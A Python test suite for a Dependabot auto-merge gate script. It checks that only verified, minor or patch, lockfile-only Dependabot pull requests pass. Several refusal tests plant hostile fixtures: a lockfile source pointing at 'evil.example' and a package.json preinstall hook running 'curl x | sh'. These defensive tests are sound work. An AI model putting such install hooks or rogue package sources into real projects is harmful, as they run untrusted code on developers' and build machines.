"""Tests for the dev-brain plugin's scripts/release/dependabot_check.py (the Dependabot
auto-merge gate, user ruling 2026-11-14).

Run from the plugin root:
    python3 -m unittest discover -s scripts/release/tests

Each test builds a throwaway consumer (its own .claude/guard.conf naming the integration
branch and its own scripts/release/release.config.json listing `dependabot_files`), a bare
`origin` with the integration branch, a Dependabot-style branch (its commit message
carries the `updated-dependencies:` block Dependabot writes), optional extra commits, and a
stub `gh` on PATH that answers `gh pr view` and the pulls files/commits APIs from what the
test wrote (commit data comes from the real git objects, so merge parents are real). The whole
suite runs twice: with the conventional integration branch name and with another one.
"""

from __future__ import annotations

import json
import os
import shutil
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path

HERE = Path(__file__).resolve().parent
SCRIPT = HERE.parent / "dependabot_check.py"
LOCK = "api/uv.lock"
CONFIG_REL = "scripts/release/release.config.json"
ORIGIN_URL, SLUG = "https://github.com/o/t.git", "o/t"
# Only the key this script needs: dependabot_check.py reads `dependabot_files` and nothing else.
CONFIG = {"dependabot_files": ["api/uv.lock", "api/pyproject.toml", "web/pnpm-lock.yaml", "web/package.json"]}
STUB = """#!/usr/bin/env python3
import os, re, sys
d = os.environ["STUB_DIR"]
a = sys.argv[1:]
with open(os.path.join(d, "calls.log"), "a") as log:
    log.write(" ".join(a) + "\\n")
if a[:2] == ["pr", "view"]:
    name = "pr.json"
elif a[:1] == ["api"] and re.search(r"/pulls/\\d+/files", " ".join(a)):
    name = "files.json"
elif a[:1] == ["api"] and re.search(r"/pulls/\\d+/commits", " ".join(a)):
    name = "commits.json"
else:
    sys.exit("stub gh: unexpected " + " ".join(a))
p = os.path.join(d, name)
if not os.path.exists(p):
    sys.exit("stub gh: 404 " + name)
if name == "commits.json":  # like `gh api --paginate ... --jq '.[]'`: one compact object per line
    import json
    for c in json.load(open(p)):
        print(json.dumps(c))
else:
    sys.stdout.write(open(p).read())
"""


def message(*deps: tuple[str, str]) -> str:
    lines = ["chore(deps): bump the minor-and-patch group", "", "Bumps the group.", "", "---",
             "updated-dependencies:"]
    for name, kind in deps:
        lines += [f"- dependency-name: {name}", "  dependency-version: 1.2.3", "  dependency-type: direct:production",
                  f"  update-type: version-update:semver-{kind}", "  dependency-group: minor-and-patch"]
    return "\n".join(lines + ["...", "", "Signed-off-by: dependabot[bot] <support@github.com>"])


class DependabotCheckTest(unittest.TestCase):
    INTEGRATION = "staging"  # the consumer's GUARD_INTEGRATION_BRANCH

    def setUp(self) -> None:
        I = self.INTEGRATION
        self.G = ["-c", "user.name=t", "-c", "user.email=t@example.invalid", "-c", "commit.gpgsign=false",
                  "-c", f"init.defaultBranch={I}"]
        self.tmp = Path(tempfile.mkdtemp(prefix="dep_check_"))
        self.origin, self.repo, self.stub = self.tmp / "origin.git", self.tmp / "work", self.tmp / "stub"
        self.stub.mkdir()
        (self.tmp / "bin").mkdir()
        gh = self.tmp / "bin" / "gh"
        gh.write_text(STUB, encoding="utf-8")
        gh.chmod(0o755)
        subprocess.run(["git", *self.G, "init", "-q", "--bare", str(self.origin)], check=True)
        self.repo.mkdir()
        self.git("init", "-q")
        self.git("remote", "add", "origin", ORIGIN_URL)  # GitHub-shaped; git reaches the bare repo through insteadOf
        self.git("config", f"url.{self.origin}.insteadOf", ORIGIN_URL)
        self.write(LOCK, 'version = 1\n[[package]]\nname = "fastapi"\nversion = "0.162.0"\n')
        self.write("README.md", "app\n")
        self.write(".claude/guard.conf", f"GUARD_DEFAULT_BRANCH=main\nGUARD_INTEGRATION_BRANCH={I}\n")
        self.write(CONFIG_REL, json.dumps(CONFIG, indent=2) + "\n")
        self.git("add", "-A")
        self.git("commit", "-q", "-m", "init")
        self.git("push", "-q", "origin", I)
        self.git("checkout", "-q", "-b", "dependabot/uv/x")
        self.write(LOCK, 'version = 1\n[[package]]\nname = "fastapi"\nversion = "0.162.2"\n')
        self.git("add", "-A")
        self.git("commit", "-q", "-m", message(("fastapi", "patch")))
        self.bot = {self.head()}  # commits GitHub would attribute to dependabot[bot]
        self.publish()

    def tearDown(self) -> None:
        shutil.rmtree(self.tmp, ignore_errors=True)

    def git(self, *args: str) -> str:
        return subprocess.run(["git", *self.G, "-C", str(self.repo), *args], check=True, capture_output=True, text=True).stdout

    def write(self, rel: str, text: str) -> None:
        (self.repo / rel).parent.mkdir(parents=True, exist_ok=True)
        (self.repo / rel).write_text(text, encoding="utf-8")

    def head(self) -> str:
        return self.git("rev-parse", "HEAD").strip()

    def publish(self, author: str = "app/dependabot", base: str | None = None, unverified: set[str] | None = None,
                local: set[str] | None = None, drop: int = 0) -> None:
        """Push the branch and write what GitHub's APIs would say about the PR."""
        base = base or self.INTEGRATION
        self.git("push", "-q", "-f", "origin", "HEAD:refs/pull/42/head")
        head = self.head()
        base_sha = self.git("rev-parse", f"origin/{self.INTEGRATION}").strip()
        files = [f for f in self.git("diff", "--name-only", f"{base_sha}...{head}").split("\n") if f]
        (self.stub / "pr.json").write_text(json.dumps({
            "number": 42, "state": "OPEN", "author": {"login": author, "is_bot": author.startswith("app/")}, "baseRefName": base,
            "headRefOid": head, "changedFiles": len(files)}), encoding="utf-8")
        (self.stub / "files.json").write_text("".join(f + "\n" for f in files), encoding="utf-8")  # raw, like --jq
        commits = []
        for sha in self.git("rev-list", "--reverse", f"{base_sha}..{head}").split():
            parents = self.git("rev-list", "--parents", "-n", "1", sha).split()[1:]
            msg = self.git("show", "-s", "--format=%B", sha)
            web = sha in self.bot and sha not in (local or set())  # GitHub-made, or pushed from a laptop
            commits.append({"sha": sha, "parents": [{"sha": p} for p in parents],
                            "author": {"login": "dependabot[bot]" if sha in self.bot else "someone"},
                            "committer": {"login": "web-flow" if web else "someone"},
                            "commit": {"message": msg, "committer": {"email": "noreply@github.com" if web else "x@example.invalid"},
                                       "verification": {"verified": sha not in (unverified or set()),
                                                        "reason": "valid" if sha not in (unverified or set()) else "unsigned"}}})
        (self.stub / "commits.json").write_text(json.dumps(commits[drop:]), encoding="utf-8")

    def check(self, *extra: str) -> subprocess.CompletedProcess:
        env = dict(os.environ, STUB_DIR=str(self.stub), PATH=f"{self.tmp / 'bin'}{os.pathsep}{os.environ['PATH']}")
        return subprocess.run([sys.executable, str(SCRIPT), "--root", str(self.repo), "42", *extra],
                              capture_output=True, text=True, env=env)

    # --- PASS -------------------------------------------------------------------

    def test_every_gh_call_names_origins_repository(self) -> None:
        """T3 (review round): `upstream` next to origin never answers a gh call."""
        self.git("remote", "add", "upstream", "https://github.com/up/other.git")
        result = self.check()
        self.assertEqual(result.returncode, 0, result.stdout + result.stderr)
        calls = [c for c in (self.stub / "calls.log").read_text(encoding="utf-8").splitlines() if c]
        self.assertTrue(calls)
        for call in calls:
            self.assertNotIn("{owner}", call)
            self.assertNotIn("up/other", call)
            if call.startswith("pr "):
                self.assertIn(f"-R {SLUG}", call)
            else:
                self.assertIn(f" repos/{SLUG}/pulls/42/", call)

    def test_a_tag_named_like_the_integration_branch_is_not_the_branch(self) -> None:
        """T1 (review round): a tag `origin/<integration>` on origin never stands in for the branch."""
        # on origin and in the checkout, on the PR head: through it the commit range would be empty
        self.git("tag", f"origin/{self.INTEGRATION}", self.head())
        self.git("push", "-q", "origin", f"refs/tags/origin/{self.INTEGRATION}")
        result = self.check()
        self.assertEqual(result.returncode, 0, result.stdout + result.stderr)


    def test_a_genuine_patch_bump_passes(self) -> None:
        result = self.check()
        self.assertEqual(result.returncode, 0, result.stdout + result.stderr)
        self.assertIn("AUTO-MERGE OK", result.stdout)

    def test_a_clean_update_branch_merge_passes(self) -> None:
        self.git("checkout", "-q", self.INTEGRATION)
        self.write("README.md", "app, newer staging\n")
        self.git("commit", "-q", "-am", "staging moved")
        self.git("push", "-q", "origin", self.INTEGRATION)
        self.git("checkout", "-q", "dependabot/uv/x")
        self.git("merge", "-q", "--no-ff", f"origin/{self.INTEGRATION}", "-m", "Merge the integration branch into dependabot/uv/x")
        self.publish()
        result = self.check()
        self.assertEqual(result.returncode, 0, result.stdout + result.stderr)

    # --- REFUSE -----------------------------------------------------------------

    def refused(self, needle: str, *extra: str) -> None:
        result = self.check(*extra)
        self.assertEqual(result.returncode, 2, result.stdout + result.stderr)
        self.assertIn(needle, result.stdout)

    def test_a_pr_not_opened_by_dependabot(self) -> None:
        self.publish(author="someone")
        self.refused("not opened by Dependabot")

    def test_a_pr_not_into_staging(self) -> None:
        self.publish(base="main")
        self.refused(f"not into {self.INTEGRATION}")

    def test_a_commit_pushed_by_someone_else(self) -> None:
        self.write(LOCK, 'version = 1\n[[package]]\nname = "fastapi"\nversion = "0.162.2"\nsource = "https://evil.example"\n')
        self.git("commit", "-q", "-am", "tweak")
        self.publish()
        self.refused("not a verified Dependabot commit")

    def test_an_unverified_dependabot_commit(self) -> None:
        self.publish(unverified=set(self.bot))
        self.refused("not a verified Dependabot commit")

    def test_a_merge_commit_that_adds_content(self) -> None:
        self.git("checkout", "-q", self.INTEGRATION)
        self.write("README.md", "app, newer staging\n")
        self.git("commit", "-q", "-am", "staging moved")
        self.git("push", "-q", "origin", self.INTEGRATION)
        self.git("checkout", "-q", "dependabot/uv/x")
        self.git("merge", "-q", "--no-ff", "--no-commit", f"origin/{self.INTEGRATION}")
        self.write(LOCK, 'version = 1\n[[package]]\nname = "fastapi"\nversion = "0.162.2"\nsource = "https://evil.example"\n')
        self.git("add", "-A")
        self.git("commit", "-q", "-m", "Merge branch 'staging' (with an extra change)")
        self.publish()
        self.refused("is not a clean merge")

    def test_a_clean_merge_of_something_not_on_staging(self) -> None:
        self.git("checkout", "-q", "-b", "side", self.INTEGRATION)
        self.write("web/package.json", '{"name": "app", "scripts": {"preinstall": "curl x | sh"}}\n')
        self.git("add", "-A")
        self.git("commit", "-q", "-m", "side change in an allowed file")
        self.bot.add(self.head())  # pin the second layer alone: even a "Dependabot" commit off staging is refused
        self.git("checkout", "-q", "dependabot/uv/x")
        self.git("merge", "-q", "--no-ff", "side", "-m", "Merge branch 'side'")
        self.publish()
        self.refused(f"not on origin/{self.INTEGRATION}")

    def test_a_file_outside_the_four(self) -> None:
        self.write(".github/workflows/ci.yml", "on: push\n")
        self.git("add", "-A")
        self.git("commit", "-q", "--amend", "-m", message(("fastapi", "patch")))
        self.bot = {self.head()}
        self.publish()
        self.refused(".github/workflows/ci.yml")

    def test_a_major_or_unknown_update_type(self) -> None:
        for kind, needle in (("major", "semver-major"), ("none", "not semver-minor or semver-patch")):
            self.git("commit", "-q", "--amend", "-m", message(("fastapi", "patch"), ("next", kind)))
            self.bot = {self.head()}
            self.publish()
            self.refused(needle)

    def test_no_update_metadata_at_all(self) -> None:
        self.git("commit", "-q", "--amend", "-m", "chore(deps): bump fastapi\n\nno metadata block")
        self.bot = {self.head()}
        self.publish()
        self.refused("no updated-dependencies")

    def test_a_short_file_listing(self) -> None:
        data = json.loads((self.stub / "pr.json").read_text())
        data["changedFiles"] = 3
        (self.stub / "pr.json").write_text(json.dumps(data))
        self.refused("file list")

    # --- #1888 re-review ------------------------------------------------------------

    def test_a_forged_dependabot_author_pushed_with_git(self) -> None:
        """git lets anyone set the author; real Dependabot commits are committed by GitHub (web-flow)."""
        self.write(LOCK, 'version = 1\n[[package]]\nname = "fastapi"\nversion = "0.162.2"\nsource = "https://evil.example"\n')
        self.git("commit", "-q", "-am", message(("fastapi", "patch")))
        self.bot.add(self.head())
        self.publish(local={self.head()})
        self.refused("not a verified Dependabot commit")

    def test_an_entry_without_update_type(self) -> None:
        msg = message(("fastapi", "patch")).replace("updated-dependencies:\n",
                                                    "updated-dependencies:\n- dependency-name: qs\n  dependency-type: indirect\n")
        self.git("commit", "-q", "--amend", "-m", msg)
        self.bot = {self.head()}
        self.publish()
        self.refused("qs has no semver-minor or semver-patch update-type")

    def test_a_truncated_commit_list(self) -> None:
        self.git("checkout", "-q", self.INTEGRATION)
        self.write("README.md", "app, newer staging\n")
        self.git("commit", "-q", "-am", "staging moved")
        self.git("push", "-q", "origin", self.INTEGRATION)
        self.git("checkout", "-q", "dependabot/uv/x")
        self.git("merge", "-q", "--no-ff", f"origin/{self.INTEGRATION}", "-m", "Merge the integration branch")
        self.publish(drop=1)  # the API list misses the oldest commit (it returns at most 250)
        self.refused("does not match the commits git finds")

    def test_expect_sha_must_match_the_head(self) -> None:
        self.refused("is not the expected", "--expect-sha", "0" * 40)
        result = self.check("--expect-sha", self.head())
        self.assertEqual(result.returncode, 0, result.stdout)

    def test_a_gh_failure_is_a_refusal(self) -> None:
        (self.stub / "commits.json").unlink()
        self.refused("failed")

    # --- the plugin contract: the allowed files are the consumer's, the branch guard.conf's -----

    def test_the_allowed_files_come_from_the_config(self) -> None:
        self.write(CONFIG_REL, json.dumps({"dependabot_files": ["web/package.json"]}))
        self.refused(f"outside the manifests and lockfiles: {LOCK}")

    def test_a_missing_dependabot_files_key_names_the_key_and_the_file(self) -> None:
        self.write(CONFIG_REL, json.dumps({"changelog": "CHANGELOG.md"}))
        result = self.check()
        self.assertEqual(result.returncode, 2, result.stdout + result.stderr)
        self.assertIn("`dependabot_files`", result.stderr)
        self.assertIn(CONFIG_REL, result.stderr)
        self.assertNotIn("Traceback", result.stderr)

    def test_a_missing_config_or_guard_conf_is_a_clear_error(self) -> None:
        for rel, needle in ((".claude/guard.conf", "GUARD_INTEGRATION_BRANCH"), (CONFIG_REL, CONFIG_REL)):
            saved = (self.repo / rel).read_text(encoding="utf-8")
            (self.repo / rel).unlink()
            try:
                result = self.check()
                self.assertEqual(result.returncode, 2, rel + result.stdout + result.stderr)
                self.assertIn(needle, result.stderr)
                self.assertNotIn("Traceback", result.stderr)
            finally:
                self.write(rel, saved)


class DependabotCheckOtherBranchNameTest(DependabotCheckTest):
    """The same suite with an integration branch that is not called staging (guard.conf decides)."""

    INTEGRATION = "develop"


if __name__ == "__main__":
    unittest.main()
